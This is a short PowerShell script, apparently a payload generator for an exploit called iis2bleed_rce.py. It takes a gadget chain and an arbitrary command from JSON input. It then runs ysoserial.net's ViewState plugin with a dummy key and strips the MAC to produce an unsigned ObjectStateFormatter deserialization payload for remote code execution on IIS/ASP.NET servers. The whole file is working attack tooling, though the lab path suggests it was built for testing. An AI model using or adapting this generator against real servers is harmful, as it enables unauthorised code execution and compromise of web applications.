# Unsigned LosFormatter payload generator for iis2bleed_rce.py.
# Contract: JSON {"gadget","command","generator","validationalg"} on stdin,
# base64 of the unsigned ObjectStateFormatter payload on stdout.
# Runs ysoserial.net's ViewState plugin with a dummy key and strips the dummy MAC.
$ErrorActionPreference = 'Stop'
$req = [Console]::In.ReadToEnd() | ConvertFrom-Json
$ys = 'C:\lab\ysoserial\Release\ysoserial.exe'
$dummy = '0' * 64
$out = & $ys -p ViewState -g $req.gadget -c $req.command `
    --generator=$($req.generator) --validationalg=$($req.validationalg) `
    --validationkey=$dummy --showraw | Out-String
$raw = [Convert]::FromBase64String($out.Trim())
$maclen = @{ 'SHA1' = 20; 'HMACSHA256' = 32; 'HMACSHA384' = 48; 'HMACSHA512' = 64; 'MD5' = 16 }[$req.validationalg]
if (-not $maclen) { throw "unknown validation algorithm $($req.validationalg)" }
[Convert]::ToBase64String($raw, 0, $raw.Length - $maclen)
